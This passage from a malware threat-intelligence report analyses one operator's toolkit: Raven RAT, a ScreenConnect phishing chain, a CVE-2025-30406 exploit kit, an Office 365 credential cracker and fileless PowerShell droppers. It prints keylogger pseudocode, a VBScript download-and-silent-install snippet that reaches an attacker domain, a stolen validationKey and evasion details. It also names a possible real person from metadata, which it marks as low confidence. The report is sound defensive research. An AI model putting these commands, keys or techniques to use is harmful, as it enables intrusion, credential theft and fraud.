  > **Important distinction:** This is a form-submission keylogger, not a full keystroke capture. It fires only on Enter key release (form submit) and left mouse button release (button click), then flushes whatever was typed into the accumulation buffer. Decompiled `TOThread.Execute` loop (high-level decompiler output):
  >
  > ```
  > while not TThread.Terminated:
  >   if GetAsyncKeyState(0x0D) != 0:       // Enter key down
  >     spin until Enter released
  >     if keystroke_buffer != empty:
  >       sub_6baa88(keystroke_buffer)       // send buffer to C2
  >     clear_buffer()
  >   if GetAsyncKeyState(0x01) != 0:       // Left mouse button down
  >     spin until button released
  >     if keystroke_buffer != empty:
  >       sub_6baa88(keystroke_buffer)       // send buffer to C2
  >     clear_buffer()
  >   sleep(1)
  > ```
  >
  > This implementation avoids `SetWindowsHookEx WH_KEYBOARD_LL`, a commonly monitored API. `GetAsyncKeyState` is used legitimately by games and accessibility tools, generating no hook-registration events for security tools to observe.
- Process manager: kills processes via `taskkill /f /im [name]` via `CreateProcessW(CREATE_NO_WINDOW)`
- Remote shell: `CreateProcessW`
- File upload and execute: opcode `0x55`: writes to `%TEMP%` via `GetTempPathW`, executes
- Screenshot capture: on-demand PNG via GDI+ (PNG level 7 compression)
- Hidden VNC (`THiddenVNC`/`THiddenVNCThread`/`THVNCInputThread`) via `CreateDesktop()`: creates isolated hidden Windows desktop; delta framing for bandwidth efficiency; callback port 6968
- **Cryptocurrency wallet theft**: four named TEdit (form field) targets: **Exodus, Atomic Wallet, Guarda, Wasabi**
- Persistence: writes `SOFTWARE\Microsoft\Windows\CurrentVersion\Run` key, value name `WindowsService`
- SOCKS proxy: full `TIdSocksInfo` implementation
- SSL/TLS: `TIdSSLIOHandlerSocketBase` compiled in

**HVNC Implementation (from `HVNC.pas` source):**
Creates a hidden Windows desktop via `CreateDesktop()` with `GENERIC_ALL` access. Chrome is launched into the hidden desktop with all rendering acceleration disabled to ensure compatibility in the off-screen context:

```
[c]md.exe /c "start /max chrome.exe --no-sandbox --allow-no-sandbox-job
  --disable-3d-apis --disable-gpu --disable-d3d11"
```

Delta framing transmits only changed screen regions. Input relay accepts `0x69` (keystroke via `WM_KEYDOWN`), `0x71` (mouse click via `WM_LBUTTONDOWN/UP`), `0x67` (full frame request). Callback port `6968`. Requires Python 3.9.0 with Flask, requests, waitress for the relay server component.

**Operator C2 Panel, `vicTest.exe` (Accidentally Uploaded):**

- Caption: `Raven Loader`; panel build date: `04-13-2025`
- Server listen port: `8777`; HVNC callback port: `6968`
- Operator handle: `Steffz` (hardcoded, "Welcome Back Steffz!")
- About section credits: `ZeroTrace / NeverTrace`
- **Operator real name recovered:** `Stefan Yosifov`, recovered from `pdf:Author` XMP metadata embedded in `Main.dfm` source file (Canva account `UAGcXl67Or4`, document `DAGlzS2GcRU`, design title `Raven Botnet - 1`)

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/raven_loader_caption.png" | relative_url }}" alt="Main.dfm source from vicTest.exe showing Caption = 'Raven Loader' at line 7">
  <figcaption><em>Figure 6: <code>Main.dfm</code> source from <code>vicTest.exe</code>, the accidentally uploaded Raven RAT operator panel. The window title <code>'Raven Loader'</code> at line 7 confirms this is the operator's own C2 control interface, not a victim stub.</em></figcaption>
</figure>

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/operator_handle.png" | relative_url }}" alt="Main.dfm source showing Caption = 'Welcome Back Steffz!' hardcoded in the C2 panel">
  <figcaption><em>Figure 7: <code>Main.dfm</code> source confirming the operator's handle, <code>'Welcome Back Steffz!'</code> hardcoded as a UI label in the C2 panel. This is DEFINITE-confidence identity evidence: the string is embedded in the panel's own source code, not extracted from a log or metadata field.</em></figcaption>
</figure>

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/Zerotrace.png" | relative_url }}" alt="Main.dfm source showing Caption = 'Author ~ ZeroTrace / NeverTrace' in the About panel">
  <figcaption><em>Figure 8: <code>Main.dfm</code> source showing the About panel caption <code>'Author ~ ZeroTrace / NeverTrace'</code>, the threat actor's self-identified brand embedded directly in the Raven RAT operator panel source code. This corroborates the ZeroTrace attribution recovered independently by CYFIRMA.</em></figcaption>
</figure>

> **Important caveat on "Stefan Yosifov":** This name is the value of the `pdf:Author` XMP field in the Canva account that created the Raven RAT logo. Delphi strips this metadata during compilation. It appears in the source file only, not in the compiled binary. This represents a lead for further investigation, not confirmed attribution to a real person. Confidence for this as a real-world identity: LOW, single source, no independent corroboration found in accessible OSINT.

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/author.png" | relative_url }}" alt="XMP metadata extraction output showing pdf:Author Stefan Yosifov and Canva document details">
  <figcaption><em>Figure 9: XMP metadata extracted from the PNG logo embedded in <code>Main.dfm</code>. The <code>pdf:Author</code> field value <code>Stefan Yosifov</code>, Canva document <code>DAGlzS2GcRU</code>, and user account <code>UAGcXl67Or4</code> are confirmed artifact values. The document title <code>'Raven Botnet - 1'</code> confirms this logo was created specifically for the Raven RAT project. Real-world identity confidence: LOW, single source, no independent corroboration.</em></figcaption>
</figure>

The accidental upload of the operator's C2 panel is the single biggest intelligence windfall in this campaign. It exposes the server architecture, the operator's handle, the product branding, and embedded metadata leading to a Canva account. Their use of a commercial Delphi IDE indicates financial investment in development tooling, which fits a financially motivated individual better than a casual actor using free tools.

---

### 5f. ConnectWise ScreenConnect Abuse

> **Analyst note:** ConnectWise ScreenConnect is a legitimate IT remote support tool. The attacker abuses it by tricking victims into installing it via a fake domain. Most security products allow-list ScreenConnect by default, so no malware alert fires and the attacker gains persistent remote access.

I hold this DEFINITE, with the DomainTools Iris HTTP server header confirmed on both operator domains, the `Attachment.vbs` delivery chain fully analyzed, and 500 pre-generated session links recovered.

**Why ScreenConnect was chosen:**

- Legitimately Authenticode-signed: passes binary reputation checks
- Classified as remote support software, not malware, by most antivirus/EDR solutions
- Permitted through corporate firewalls and allow-listed in many security policies
- No user interaction required once installed silently

**Delivery Chain: `Attachment.vbs` (SHA256: `fdca9ee6e64d67795cd48c5740fa54f509b00bff3e2e94d5f7863e21b23da7f6`, 2,187 bytes):**

1. VBScript requests UAC elevation via `Shell.Application.ShellExecute` with `runas` verb
2. Downloads ScreenConnect MSI using `MSXML2.ServerXMLHTTP.6.0` with SSL certificate validation deliberately bypassed:
  ```vbscript
   [o]HTTP.setOption 2, 13056  ' 0x3300 — disables SSL cert validation entirely
   oHTTP.Open "GET", "hxxps://chainconnects[.]net/Bin/support.ClientSetup.msi?e=Access&y=Guest", False
   oHTTP.Send
  ```
3. Silent install: `msiexec /i [msi] /quiet ALLUSERS=2`
4. Downloads and opens a real Social Security Administration PDF as victim decoy
5. Writes debug log to `%TEMP%\test_debug.txt` (OPSEC failure, timestamps and HTTP status codes visible to forensic analysts)

**500 Pre-Generated Session Links (`final_links.txt`):**
Generated by `screen.py` (author: `@rockbelling`) via Chrome automation (Playwright) using the operator's admin panel. Each link contains a unique UUID session identifier. Critically, all 500 links share the same static RSA public key (2048-bit, documented in Section 10 investigation guidance), confirming single-operator deployment. These links are ready for distribution via phishing, SMS, or social engineering and have not been used yet as of discovery.

This matters because the combination of a legitimate signed installer, a decoy document, and a real domain name (`chainconnects[.]net`, which mimics "ConnectWise ScreenConnect") makes the delivery chain highly effective even against users with basic security awareness training. The `?e=Access&y=Guest` URL parameter pattern is consistent with documented ScreenConnect phishing campaigns that use Access+Guest session mode to allow unattended access.

---

### 5g. CVE-2025-30406 Exploit Kit

> **Analyst note:** CVE-2025-30406 (CVSS 9.0) lets an attacker who possesses a web server's `machineKey` configuration values execute arbitrary OS commands on that server. The exploit kit here contains a path-derived `generator` value unique to one specific application instance, confirming the operator already obtained that target's `web.config`.

I hold this HIGH, on the CISA KEV catalog (Tier 1), Huntress documentation (Tier 2), and Stage 1 technical analysis confirming the exploit structure and hardcoded victim-specific values.

The CVE carries CVSS 9.0. It affects Gladinet CentreStack and Triofox, and more broadly any ASP.NET application where an attacker has obtained the `machineKey` configuration values. It was added to CISA KEV in April 2025 and exploited as a zero-day before the patch shipped.

**Components Found:**

- `exploit.py`: Python exploit script
- `ysoserial.exe` (SHA256: `3b62ba4040d0d470521dce089c13cd8491d1463acbcc8391a49923caa02c08e9`), public .NET deserialization exploit generator (GitHub: `pwntester/ysoserial.net`)
- `server.py`: HTTP listener to receive command output
- `sctt.py`: auxiliary script
- `README (2).md`: operator documentation

**Hardcoded Victim-Specific Values:**

```
validationKey: 5496832242CC3228E292EEFFCDA089149D789E0C4D7C1A5D02BC542F7C6279BE9DD770C9EDD5D67C66B7E621411D3E57EA181BBF89FD21957DCDDFACFD926E16
generator:     3FE2630A (path-derived — unique to one deployed application instance)
algorithm:     HMACSHA256
gadget chain:  TextFormattingRunProperties (.NET WPF deserialization)
```

**Exploitation Mechanism:**
The `generator` value `3FE2630A` is derived from the application's physical path on disk. It is mathematically unique to a single deployed application instance. Its presence in the exploit kit confirms the operator previously obtained the target's `web.config` file. This is a targeted follow-on attack against a partially compromised system, not opportunistic mass exploitation.

The `TextFormattingRunProperties` gadget chain targets `Microsoft.VisualStudio.Text.Formatting.TextFormattingRunProperties`, which implements `ISerializable`. A malicious XAML payload in the `ForegroundBrush` property is parsed by `XamlReader.Parse()`, triggering `System.Diagnostics.Process.Start()` with attacker-controlled arguments, arbitrary OS command execution in the IIS worker process context.

One distinction matters. This exploit kit is NOT the Gladinet CentreStack mass-exploitation variant associated with the CL0P ransomware group, per Huntress reporting. The custom `generator` value confirms a non-Gladinet, non-mass-exploitation target, and I identified no overlap with CL0P TTPs or infrastructure.

---

### 5h. BAK3R Office 365 Credential Cracker

> **Analyst note:** BAK3R automatically tests stolen credential pairs against Microsoft Office 365 SMTP servers at 25 concurrent threads. Valid credentials are written to a separate file for use in business email compromise or further network access.

I hold this DEFINITE, with the script recovered and `BAD-BAK3R.txt` confirming 58 recent failed O365 attempts on the server.

**Author attribution (from `Office_Cracker.py` source):** Telegram `@BAK34_TMW`; Discord `825505380452925470`

**Functionality:**

- Target: `smtp.office365.com:587` (SMTP AUTH / Microsoft 365)
- 25 concurrent threads; SMTP EHLO → STARTTLS → AUTH LOGIN per attempt
- On success: uses the compromised account itself to notify operator via email; writes to `LIVE-BAK3R.txt`
- Failed attempts logged to `BAD-BAK3R.txt`

There is evidence of active use. `BAD-BAK3R.txt`, holding 58 failed O365 authentication attempts, was present on the server, which confirms BAK3R has been run against the 9.1M credential database.

---

### 5i. PowerShell Fileless Droppers

> **Analyst note:** `puf.ps1` and `sync.ps1` are 13-layer nested PowerShell droppers. Each hex-decodes an embedded .NET PE and executes it via `Assembly.Load()` entirely in memory, writing nothing to disk. Standard antivirus file-scanning cannot detect a payload that never touches the hard drive.

I hold this DEFINITE for the scripts themselves, which were recovered and analyzed, and MODERATE that they deliver an Aspdkzb-family payload, on size correlation.

The files are `puf.ps1` (689KB) and `sync.ps1` (671KB), structurally identical 197-line fileless PE droppers.

For anti-analysis they use 13 levels of nested `Try{} Catch{}` blocks, which makes automated parsing and emulation-based detection significantly harder.

**Mechanism:**

1. Core function `onyx` hex-decodes the embedded PE (`$gsod` holds MZ/DOS header `4D5A9000...`)
2. Embedded PE: 32-bit .NET assembly (~310KB), sections `.text`, `.rsrc`, `.reloc`
3. `[System.Reflection.Assembly]::Load($bytes)`, in-memory execution, no disk write
4. Two different builds: `puf.ps1` PE timestamp `8FB8A667`; `sync.ps1` PE timestamp `AF4EE2DB`

The size correlates with the Aspdkzb cluster. The decoded PE size of roughly 310KB lines up with the Aspdkzb Stage 1 files at 312-325KB, which puts me at MODERATE that these droppers deliver the same loader family.

---

### 5j. vlc_boxed.exe: DGA-Capable Unknown Family

> **Analyst note:** `vlc_boxed.exe` masquerades as a VLC media player component and uses a domain generation algorithm (DGA) to contact C2, automatically generating new domain names at runtime, making IP or domain blacklisting ineffective. The inner payload family remains unidentified because Enigma Virtual Box protection blocks static analysis.

I hold the DGA behavior HIGH, confirmed dynamically, and the inner payload family INSUFFICIENT, because Enigma Virtual Box protection prevents static analysis and the family stays unidentified.

**File:** `vlc_boxed.exe` | SHA256: `7a848e3509c5945f1104c0baa89032ac6e329a84844ca6bf4177b9308d98b2d3` | 10.3MB | MSVC 14.41 (VS 2022) + Enigma Virtual Box wrapper

**Dynamic Analysis Findings:**

- T+1s: Anti-analysis probe, enumerated monitoring-tool artefact paths under `%UserProfile%`; environment-aware, confirming sandbox-detection capability (DEFINITE)
- T+1s: Persistence established, `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\vlctask = %APPDATA%\vlcapp\vlc.exe`
- Target binary `%APPDATA%\vlcapp\vlc.exe` NOT dropped: C2 gating; payload requires successful C2 contact before download
- DNS queries issued via `svchost.exe` (Windows DNS Client): the resolved DGA domains were not captured and remain available for future extraction
- 8 virtual filesystem components extracted by Enigma VB at runtime: sizes 116KB, 184KB, 208KB, 460KB, 516KB, 1.7MB, **4.7MB** (`evb3489.tmp`, primary payload module candidate)
- Process survived full 300-second analysis window; 2 threads only; no child processes

One gap remains. The 4.7MB `evb3489.tmp` component needs unpacking in an isolated VM to identify the inner payload family, and the DGA domain names were not captured, so PCAP extraction is the recommended next step.

Enigma Virtual Box is a commercial application virtualization tool.

---

## 6. Attack Chain Reconstruction: Kill Chain
{: .hl-tier-2}
{: .hl-tab-chain}

> **Analyst note:** This section reconstructs the full attack chain from initial access through persistence and fraud. Three parallel delivery vectors are documented; most victim encounters begin with Vector A (phishing email).

### Phase 1: Initial Access: Three Parallel Vectors

> **Analyst note:** Three concurrent access vectors operate simultaneously: phishing email (VBScript dropper), bulk ScreenConnect link distribution, and a targeted server-side exploit (CVE-2025-30406). All three are documented with full technical evidence.

**Vector A: Email Phishing via VBScript (ScreenConnect):**
Victim receives phishing email with `Attachment.vbs` → user double-clicks → Windows UAC prompt appears → user approves → `Attachment.vbs` silently downloads ScreenConnect MSI from `chainconnects[.]net/Bin/support.ClientSetup.msi?e=Access&y=Guest` (SSL validation deliberately bypassed) → `msiexec /i [msi] /quiet ALLUSERS=2` installs silently → ScreenConnect connects to `adminxyzhosting[.]com:8041` → SSA PDF decoy opens to distract victim → operator has persistent GUI remote access.

**Vector B: Bulk Phishing Link Distribution (ScreenConnect):**
`screen.py` (run from operator's Windows Administrator session) automates Chrome via Playwright to bulk-generate 500 unique ScreenConnect session links → links distributed via phishing email, SMS, or social engineering → victim clicks link → `Update.Client.exe` downloads from `adminxyzhosting[.]com` → connects to relay → operator has persistent access.

**Vector C: Server-Side Exploitation (CVE-2025-30406):**
Operator possesses victim web server's `web.config` (from prior access) → `exploit.py` + `ysoserial.exe` generates HMACSHA256-signed ViewState payload using stolen `validationKey` and path-derived `generator 3FE2630A` → HTTP POST to vulnerable ASP.NET endpoint → server deserializes payload → `TextFormattingRunProperties` gadget triggers `XamlReader.Parse()` → arbitrary OS command executes → output exfiltrated to `server.py` HTTP listener → full RCE on web server with IIS worker process privileges.

---

### Phase 2: Payload Staging (Post-Initial-Access)

> **Analyst note:** After initial access via ScreenConnect or CVE RCE, the operator executes a PowerShell fileless dropper that chains through three loader stages entirely in memory. No disk writes at any stage, defeating file-based antivirus.

Once initial access is established (ScreenConnect or CVE RCE):

First the operator executes `puf.ps1` or `sync.ps1` via a remote shell.
Second, PowerShell decodes the hex-embedded PE entirely in memory, through 13 levels of nested anti-analysis wrappers.
Third, `[System.Reflection.Assembly]::Load($bytes)` executes the .NET assembly from memory.
Fourth, Aspdkzb Stage 1 runs, decrypts with AES-256 and GZip, and calls `Assembly.Load()` to bring Zvafsyattl Stage 2 into memory.
Fifth, a TEA cipher decrypt feeds another `Assembly.Load()`, putting Faidowra.dll Stage 3 in memory.
Sixth, PureRAT v4.1.9 initializes and connects to `185[.]49[.]126[.]140:56001`, falling back to 56002 or 56003 on retry.

---

### Phase 3: RAT Deployment and Persistence

> **Analyst note:** The operator installs multiple RAT families in parallel, if one is detected and removed, the others maintain access. Registry Run key persistence ensures all survive reboots. ScreenConnect persists as a legitimate Windows service, which standard malware-removal tools may not uninstall.

**XWorm path:**
`XwormLoader.exe` → 11-stage reflective load (no disk write) → XWorm .NET stub active in memory → connects `185[.]49[.]126[.]140:5000` → full RAT active (keylogger, screenshot, credentials, HVNC, proxy, ransomware on-demand)

**Raven RAT path (when operator chooses to deploy):**
Operator runs `vicTest.exe` on their server (port 8777 listener) → compiled victim stub deployed to target → victim stub connects to `[operator IP]:8777` → HVNC creates hidden Windows desktop → Chrome launched in hidden session with no-sandbox flags → operator controls browser session invisibly

**Persistence mechanisms installed:**

- `HKCU\SOFTWARE\XWorm`: XWorm runtime configuration storage
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\vlctask = %APPDATA%\vlcapp\vlc.exe` (vlc_boxed.exe)
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsService` (Raven RAT)
- ScreenConnect service installed as legitimate remote support software (persists as Windows service)

---

### Phase 4: Credential Harvesting and Fraud

> **Analyst note:** With access and persistence established, the operator runs four credential-theft and fraud channels in parallel: keylogger, browser credential recovery, HVNC hidden sessions for financial account takeover, and clipboard hijacking for cryptocurrency theft.

- **XWorm keylogger:** Captures all keystrokes → transmitted to C2 every beacon cycle
- **XWorm `RunRecovery` plugin:** Extracts saved browser passwords and stored credentials
- **BAK3R cracker:** Tests 9.1M combo list against `smtp.office365.com:587` → valid O365 accounts → BEC capability, further network access
- **PureHVNC hidden browser session:** Operator logs into banking/crypto/email accounts in hidden desktop, invisible to victim
- **Raven RAT wallet theft:** Four named TEdit form fields target Exodus, Atomic Wallet, Guarda, and Wasabi cryptocurrency wallets
- **XWorm Clipper:** Monitors clipboard; replaces any BTC, ETH, or TRC20 address with operator's wallet address → all cryptocurrency transactions silently redirected

---

## 7. Threat Intelligence Context
{: .hl-tier-2}
{: .hl-tab-timeline}

### Infrastructure Overview

The infrastructure splits into two clusters. The C2 server at `185[.]49[.]126[.]140` (AS834, IPXO, Netherlands) carries all malware C2 traffic: four separate malware services run simultaneously across seven ports. The domain `adminxyzhosting[.]com` carries a PTR record pointing directly at this IP, tying the ScreenConnect relay domain to the C2 server.

The PureRAT TLS certificate (`CN=Ayzyqztcoa`) dates to November 2024, and domain registration corroborates that timeline independently: `adminxyzhosting[.]com` was registered on 2024-10-23, with ScreenConnect deployed to the server within 25 days. Neither has been taken down as of the analysis date (2026-03-16). I hold AS834 as suspected abuse-tolerant hosting at MODERATE confidence, resting on its IP-leasing model, a documented history of slow abuse response, and this C2 remaining active for 16+ months without action.

The staging cluster sits at `74.0.42.x` (AS40662, Layer7, Germany): three IPs in the same /24 block, all under one customer account, at HIGH confidence on a ROA-validated BGP announcement and three-source agreement. The open directory at `74[.]0[.]42[.]25` hosts the complete malware toolkit, credential databases, and operator tooling; `chainconnects[.]net` currently resolves to `74[.]0[.]42[.]162` in the same block.

Both clusters geolocate to the Aachen-Kerkrade corridor on the German-Dutch border, less than 5km apart.

### XWorm V5.6 Landscape Context

XWorm was first documented in July 2022 (developer handle "XCoder"). Version 5.6 was the final officially released version before the developer ceased operations in late 2024. Cracked copies of V5.6 subsequently proliferated across underground forums, significantly lowering the deployment skill threshold. A CloudSEK (Tier 2) report documented over 18,000 device compromises from a trojanized version of the V5.6 builder distributed to inexperienced actors. As of 2025-2026, XWorm V5.6 is among the most frequently detected commodity RAT families globally, per Cofense and Trellix (Tier 2) reporting.

The V5.6 sample in this campaign is consistent with the widely circulating cracked builder version. Port 5000 is operator-configured (not a default), not a meaningful distinguishing indicator.

XWorm reaching end of life has an implication. No security updates exist for V5.6, so the builder and stubs are static. Any XWorm V5.6 detection should be treated as a commodity cracked tool rather than a targeted nation-state capability.
(Confidence: HIGH, Tier 2: CloudSEK, Trellix, Cofense)

### PureRAT / ResolverRAT Landscape Context

The developer operates as "PureCoder" and offers PureRAT as a subscription product. The broader PureCoder ecosystem includes PureCrypter (obfuscator) and PureLogs (info-stealer). Morphisec researchers coined the name "ResolverRAT" in April 2025 for the same codebase. PureRAT activity was documented as significantly elevated through 2025, with targeting including healthcare and pharmaceutical sectors (Morphisec/Check Point Research, Tier 2), hospitality, and Russian enterprises. The version confirmed in this campaign (v4.1.9) matches all technical signatures published by Netresec (August 2025) and Check Point Research (2025).
(Confidence: MODERATE for growth figures, vendor-reported; HIGH for version identification, 11 technical signatures matched)

### ConnectWise ScreenConnect Abuse Context

ScreenConnect emerged as a frequently abused legitimate remote access tool in 2024-2025, documented across campaigns spoofing the US Social Security Administration (SSA), invoice-themed phishing, and fake IT support lures (CyberProof, Tier 2). The SSA-themed decoy PDF in `Attachment.vbs` is consistent with documented SSA impersonation patterns. The `/Bin/` directory download path and `?e=Access&y=Guest` URL parameter pattern are exact structural matches to documented ScreenConnect phishing campaigns.

ScreenConnect version 23.2.9 predates the February 2024 "SlashAndGrab" vulnerabilities (CVE-2024-1709 authentication bypass and CVE-2024-1708 path traversal RCE). These vulnerabilities are separate from the abuse pattern here. The actor is abusing ScreenConnect for legitimate remote access, not exploiting ScreenConnect server-side.
(Confidence: HIGH, Tier 2: CyberProof; Tier 1 for CVE-2024-1709/1708)

### CVE-2025-30406: Contextual Note

CVE-2025-30406 (CVSS 9.0) was added to the CISA Known Exploited Vulnerabilities catalog in April 2025 (Tier 1). Huntress researchers documented at least seven distinct organization compromises via this vulnerability. The CL0P ransomware group exploited it in mass campaigns against Gladinet CentreStack. The exploit kit in this campaign is a different, targeted adaptation against a non-Gladinet ASP.NET application, confirmed by the custom `generator` value `3FE2630A`, which is path-derived and unique to a single application instance. No CL0P infrastructure or TTP overlap was identified.
(Confidence: HIGH, Tier 1: CISA KEV; Tier 2: Huntress; HIGH for differentiation from CL0P)

### ZeroTrace / Raven RAT Operator Context

CYFIRMA (Tier 2) independently documented the ZeroTrace Team in 2025, confirming the Telegram handle `@ZeroTraceDevOfficial`, GitHub account `monroe31s`, and the handle `steffz` as artifacts in the ZeroTrace tool portfolio (specifically in Octalyn Stealer builder strings: `$name2 = "steffz"`). This cross-tool corroboration strengthens the linkage between the Raven RAT panel operator and the ZeroTrace development operation. CYFIRMA's coverage is of the Raven Stealer product line (a separate C++ infostealer); the Raven RAT (Delphi-based interactive C2 RAT) found in this campaign represents a separate, undocumented product in the ZeroTrace portfolio.
(Confidence: HIGH, Tier 2: CYFIRMA)

---

## 8. Threat Actor Assessment: ZeroTrace
{: .hl-tier-2}
{: .hl-tab-attribution}

The threat actor is ZeroTrace. I hold the operating identity at HIGH, 88 percent, and the full campaign scope at MODERATE, 72 percent.



- **Why HIGH for operating identity:** `@ZeroTraceDevOfficial` recovered directly from Raven RAT component artifacts; GitHub repository `monroe31s/Raven-RAT` is the confirmed source of the Raven RAT component; CYFIRMA (Tier 2) independently confirms these identifiers as ZeroTrace Team in "Raven Stealer Unmasked" (2025). Two converging independent evidence streams.
- **Why MODERATE for full campaign scope:** CYFIRMA's coverage is specific to Raven Stealer/Raven RAT. ZeroTrace's direct involvement in the XWorm V5.6 and PureRAT components of this operation is inferred from infrastructure co-location and operational pattern, not independently confirmed for each family.
- **What would increase confidence:** Additional Tier 2 vendor attribution linking ZeroTrace to XWorm or PureRAT deployment; Telegram OSINT on @ZeroTraceDevOfficial channel; independent corroboration of Stefan Yosifov real-world identity.

### Digital Identity Artifacts


| Artifact                          | Value                                        | Source                                                                        | Confidence                                |
| --------------------------------- | -------------------------------------------- | ----------------------------------------------------------------------------- | ----------------------------------------- |
| Operator handle                   | Steffz                                       | Raven RAT C2 panel, "Welcome Back Steffz!" hardcoded in DFM                  | DEFINITE                                  |
| Telegram channel                  | @ZeroTraceDevOfficial                        | README.md in Raven RAT source; CYFIRMA independent corroboration              | HIGH                                      |
| GitHub account                    | monroe31s (ZDev)                             | CYFIRMA confirmed; Raven-RAT repository; 7 stars, 5 forks; created 2025-05-01 | HIGH                                      |
| Canva account name (XMP metadata) | Stefan Yosifov                               | Main.dfm XMP metadata (source file, not compiled binary)                      | LOW (real-world identity, single source) |
| Canva user/document ID            | UAGcXl67Or4 / DAGlzS2GcRU                    | Main.dfm XMP metadata                                                         | DEFINITE (artifact value)                 |
| Panel build date                  | 2025-04-13                                   | vicTest.exe binary metadata                                                   | DEFINITE                                  |
| Compiler                          | Embarcadero Delphi 12.0 Athens Enterprise    | Binary PE headers (commercial IDE)                                            | HIGH                                      |
| steffz handle in separate tool    | $name2 = "steffz" in Octalyn Stealer builder | CYFIRMA independent research                                                  | HIGH                                      |
| BAK3R tool author                 | @BAK34_TMW (Telegram)                        | Office_Cracker.py source attribution                                          | DEFINITE (attribution string)             |
| ScreenConnect script author       | @rockbelling                                 | screen.py comment header                                                      | DEFINITE (attribution string)             |


<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/telegram_handle_AI.webp" | relative_url }}" alt="Raven RAT README.md showing @ZeroTraceDevOfficial Telegram link at line 10">
  <figcaption><em>Figure 10: <code>README.md</code> recovered from the Raven RAT source directory on the open directory server. The <code>@ZeroTraceDevOfficial</code> Telegram link at line 10 is the primary digital identity anchor for ZeroTrace, independently corroborated by CYFIRMA. The feature list confirms all capabilities documented through binary analysis: HVNC, keylogger, process manager, and cryptocurrency wallet theft.</em></figcaption>
</figure>

### Operator Profile

The actor is an individual operator or a small team, at most two or three people, judging by the tool diversification and the OPSEC failure rate.

**Role in ecosystem:**

- Self-identified developer of Raven RAT (ZeroTrace portfolio; tool approximately 60% complete)
- MaaS consumer for XWorm V5.6 (cracked builder), PureRAT v4.1.9 (subscription product), BAK3R tool (Telegram distributor), ConnectWise ScreenConnect (legitimate software abused)
- Credential database aggregator (procured from Telegram data broker `@ddandt02` per footer in `Corp_202M.txt`)
- CVE-2025-30406 exploit operator (adapted from public `ysoserial.net` tooling against a specific target)

On sophistication they are intermediate. They can configure and deploy multiple commodity RAT families simultaneously, develop a custom RAT from scratch to roughly 60 percent completion, and assemble a three-stage fileless loader chain from established techniques, with the specific samples in the Aspdkzb cluster undocumented publicly before this report. What they cannot do is maintain consistent operational security, having accidentally exposed the entire toolkit, source code, C2 panel and credential database.

The motivation is financial, through credential monetization, BEC enablement, ransomware-on-demand and cryptocurrency theft.

A nation-state nexus is EXCLUDED. The commodity tool mix, opportunistic financial targeting, commodity infrastructure and OPSEC failures are all inconsistent with nation-state operational standards, and no evidence supports a state nexus.

### Alternative Explanations

A second individual may manage part of the infrastructure. The "Ziad" prefix on `ziadxyzhosting[.]com` and `ziadverisontwo[.]com` does not match the Steffz identity, but a domain-name prefix is a naming pattern, not control evidence, and with WHOIS unavailable I have nothing tying those domains to any person. I keep the two-person reading as an open possibility at LOW likelihood, not MODERATE.

A false flag is LOW likelihood. Staging a realistic open directory with 32+ binaries, exposing real operator metadata, and leaving Canva account XMP data behind are all inconsistent with deliberate misdirection, and the OPSEC failure pattern contradicts sophisticated false attribution.

---

## 9. Credential and Victim Data Inventory
{: .hl-tier-2}
{: .hl-tab-victims}

| File                          | Format             | Entries   | Summary                                                                                                                                                                                  |
| ----------------------------- | ------------------ | --------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `good.txt`                    | email:password     | 4,857,789 | ~4.4M operator-assessed as valid (92.2% of entries); compiled from Gawker (2010) and OMGPOP (2012) breaches; validity rate reflects operator's own sorting, not independent verification |
| `Corp_202M.txt`               | email:password     | 2,000,006 | ~1.4M operator-assessed as valid (68.2% of entries); corporate-focused credentials from Telegram data broker @ddandt02                                                                   |
| `180k_2B.txt`                 | username:password  | 180,953   | ~180K entries; institutional/Active Directory format (username, not email); high likelihood of valid enterprise credentials                                                              |
| `US_Corp_sample.txt`          | email:password     | 10,005    | ~8.9K operator-assessed as valid (89.7% of entries); contains default password cluster (396 entries with "Welcome1") indicating helpdesk origin                                          |
| `BAD-BAK3R.txt`               | BAD=> format       | 58        | Failed Office 365 SMTP attempts; 0 confirmed valid; recent failures logged during operator testing                                                                                       |
| `cleaned_emails.txt`          | email only         | 618,010   | ~618K email addresses (Gmail accounts); no passwords; suitable for targeted phishing or account enumeration                                                                              |
| `1.txt` + `2.txt` (.edu/.org) | email only         | 856,931   | ~857K email addresses; education and nonprofit sector targeting; no passwords; enables targeted BEC against academic/charitable organizations                                            |
| Comcast files (×2)            | email only         | 151,065   | ~151K ISP customer email addresses; no passwords; enables BEC and credential stuffing against ISP portal accounts                                                                        |
| `135k_valid_crypto_leads.txt` | email only         | 133,520   | ~134K email addresses identified as cryptocurrency users; no passwords; prioritized targeting for Raven RAT wallet theft                                                                 |
| `65konlycoinbase.txt`         | email only         | 65,469    | ~65K Coinbase-associated email addresses; no passwords; high-value targets for cryptocurrency theft via HVNC                                                                             |
| Yahoo files (×2)              | email only         | 128,943   | ~129K Yahoo account email addresses; no passwords; enables targeted phishing and account takeover attempts                                                                               |
| `final_links.txt`             | ScreenConnect URLs | 500       | Pre-generated phishing session links with unique UUIDs; all 500 share same static RSA public key; ready for distribution but not yet deployed                                            |


**Total likely-valid credential pairs: ~5,853,394**
**Total entries (all files): ~9,102,793**

**Intelligence notes:**

- `good.txt` contains Gawker (2010) and OMGPOP (2012) breach fingerprint signatures, confirms breach compilation origin; credentials likely reused across current services
- `Corp_202M.txt` footer: `"Data provided by Immanuel Kant / A.K.A.Data Library / Telegram - @ddandt02 / Discord - datalibrary"`, data broker attribution
- `US_Corp_sample.txt`: 396 entries sharing password `Welcome1`, default helpdesk credential cluster indicating Active Directory/enterprise origin
- `180k_2B.txt`: `username:password` format (not `email:password`), institutional/Active Directory credential format

